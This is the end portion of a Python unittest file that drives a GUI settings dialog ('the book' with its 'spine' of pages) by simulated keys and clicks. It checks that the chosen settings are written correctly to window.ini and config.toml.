        if os.environ.get("SHOTS"): self.r.shot(Path(os.environ["SHOTS"]) / "settings.png")
        # it opens on the spine at Sending; → steps in at the strike
        self.r.key("Right", "Left", "Left"); self.r.until(lambda: "strike=2000" in ini(), 6, "a shorter strike kept in window.ini")
        # the next page is Reading: the page size, the frame, then links
        self.r.key("Tab", "Down", "Right"); self.r.until(lambda: re.search(r"\bui=1\.1\b", ini()), 6, "a bigger frame")
        self.r.key("Return"); self.r.until(lambda: re.search(r"\bui=1\b", ini()), 6, "the frame as made")
        self.r.key("Down", "Right"); self.r.until(lambda: conf.read_text().startswith('links = "straight"\n'), 6, "links open at once")
        if os.environ.get("SHOTS"): time.sleep(.4); self.r.shot(Path(os.environ["SHOTS"]) / "links-row.png")
        self.r.key("Left"); self.r.until(lambda: conf.read_text().startswith('links = "ask"\n'), 6, "and back"); conf.write_text(conf.read_text().split("\n", 1)[1])
        # a search goes to the row it found, on its own page
        self.r.type("opns on"); time.sleep(.4); self.r.key("Return"); time.sleep(.4); self.r.key("Right")
        self.r.until(lambda: 'screen = "here"' in conf.read_text(), 5, "the screen in config.toml")
        self.assertEqual(conf.read_text(), 'screen = "here"\n# mine\n[later]\nx = 1\n[strike]\non = false\n', "nothing else in the file moves")
        self.r.key("Left"); self.r.until(lambda: conf.read_text().startswith('screen = "tall"\n# mine'), 5, "and back")
        # a click on the spine turns to that page and puts the keys back on the spine; the strike is on the first
        self.r.click(95, 117); self.r.key("Right", "Right"); self.r.until(lambda: "strike=3000" in ini(), 6, "the strike, on the page the spine turned to")
        self.r.key("Escape"); time.sleep(.3); self.assertNotEqual(spot(), plain, "Esc in the rows goes back to the spine, the book still open")
        self.r.key("Escape"); self.r.until(lambda: spot() == plain, 4, "the book closed")
        self.assertEqual(self.r.complaints(), [])

    def test_up_and_down_walk_the_spine_and_right_steps_into_the_page(self):
        conf = self.r.dir / "config/hotiron/config.toml"
        spot = lambda: self.r.pixel(*self.PAPER); plain = spot()
        self.r.key("ctrl+comma"); self.r.until(lambda: spot() != plain, 4, "the book"); time.sleep(.5)
        # Sending, Reading, Window; back up to Reading and down again: the last page holds, it doesn't wrap
        self.r.key("Down", "Down", "Up", "Down", "Down", "Down", "Down", "Up", "Up")
        # on Window: → steps in at Place, ↓ is Opens on, → changes it
        self.r.key("Right", "Down", "Right"); self.r.until(lambda: 'screen = "here"' in conf.read_text(), 5, "Opens on, reached along the spine")
        # ← on a row with nothing to change goes back to the spine; there ↓ walks pages again, so → at Keys changes nothing
        self.r.key("Up", "Left", "Down", "Right", "Right"); time.sleep(.4)
        self.assertIn('screen = "here"', conf.read_text())
        self.r.key("Escape", "Escape"); self.r.until(lambda: spot() == plain, 4, "the book closed")
        self.assertEqual(self.r.complaints(), [])


if __name__ == "__main__":
    unittest.main()
